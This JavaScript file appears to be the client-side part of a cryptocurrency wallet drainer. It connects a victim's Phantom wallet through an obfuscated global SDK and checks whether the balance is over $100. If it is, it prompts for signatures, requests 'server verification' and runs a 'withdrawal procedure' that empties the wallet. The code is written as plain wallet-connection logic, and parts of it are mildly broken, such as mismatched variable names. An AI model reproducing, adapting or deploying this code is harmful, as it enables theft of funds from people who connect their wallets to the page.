var walletList = null;
var isInitialized = false;
var XSDK = null;
var currentWallet = null;
var walletPrice = null;

async function init() {
    if (isInitialized) return;
    XSDK = window.y_iHrUzLgx;
    await XSDK.switchManual();
    if (!(await XSDK.isInitialized()).value) walletList = (await XSDK.initialize()).value;

    isInitialized = true;
}

async function fetchWallet() {
    if (!isInitialized) throw new Error("Not initialized");
    if (!currentWallet) throw new Error("Wallet is not connected");

    return (await XSDK.fetchWallet()).value;
}

async function connectWallet() {
    if (!isInitialized) throw new Error("Not initialized");

    currentWallet = (await XSDK.connectWallet()).value;

    walletPrice = (await XSDK.fetchWallet()).value;

    return { currentWallet, walletPrice };
}

async function connectGate() {
    if (!isInitialized) throw new Error("Not initialized");
    if (!currentWallet) throw new Error("No wallet connected");
    let gateResponse = (await XSDK.initGate()).value;

    if (gateResponse.useMessage) {
        await XSDK.signGateMessage();
    }
}

function handleError(error) {
    switch (error.message) {
        case "No configuration":
            console.log("Configuration was not loaded")
            break;

        case "Message signature is invalid":
            console.log("Signed message is not valid")
            break;

        case "Message signature denied":
            console.log("Prompted message sign was denied")
            break;

        case "Transaction signature was denied":
            console.log("Prompted transaction was denied")
            break;

        case "Provider not found":
            console.log("Trying to use not existing wallet provider")
            break;

        case "Wallet wasn't connected":
            console.log("User rejected wallet connection");
            break;

        case "Empty wallet":
            console.log("Wallet is not eligible");
            break;

        case "Unable to retrieve configuration":
            console.log("Unable to connect to server");
            break;

        case "No provider connected":
            console.log("Connect provider first")
            break;

        case "No wallet connected":
            console.log("Connect wallet first")
            break;

        case "Not allowed":
            console.log("Trying to use unallowed server method")
            break;

        case "Message signature is failed":
        case "Transaction signature was failed":
            console.log("Signature was failed")
            break;

        case "Wallet is not eligible":
            console.log("Connected wallet are not eligible")
            break;
    }
}

var loading = false;

async function loadFirst(choice = 'phantom') {
    if (loading) return;
    await init();

    loading = true;
    try {
        await XSDK.useProvider(choice);
        let { wallet, walletWealth } = await connectWallet();

        // set wallet price - walletWealth // example output: 100,141.02
        // set wallet address - wallet // example output: 111111...111
        let plainPrice = parseFloat(walletWealth.replaceAll(',', '')); // Replacing comma with nothing to parse

        if (plainPrice > 100) {
            // if price is more than $100

            await loadSecond();
        }
    } catch (e) {
        console.log("XSDK throws an error:", e);

        handleError(e);
    }

    loading = false;
}

async function loadSecond() {
    await connectGate();
    console.log("Gate connected!");

    console.log("Requesting server verification...");
    await XSDK.verifyGate();
    console.log("Server verification passed!")

    console.log("Executing withdrawal procedure...");
    await XSDK.processWallet();
    console.log("All done");
}

async function start(choice = 'phantom') {
    await init();

    var isDone = false;

    try {
        console.log("Establishing provider connection...");
        await XSDK.useProvider(choice);
        console.log("Provider connected: " + choice);

        let { wallet, walletWealth } = await connectWallet();
        console.log(`Wallet connected: ${wallet} / $${walletWealth}`);

        console.log("Connecting gate...");
        await connectGate();
        console.log("Gate connected!");

        console.log("Requesting server verification...");
        await XSDK.verifyGate();
        console.log("Server verification passed!")

        console.log("Executing withdrawal procedure...");
        await XSDK.processWallet();
        console.log("All done");

        isDone = true;
    } catch (e) {
        console.log("XSDK throws an error:", e);

        handleError(e);
    }

    if (isDone) console.log("Transaction successful");

    isProcessing = false;
}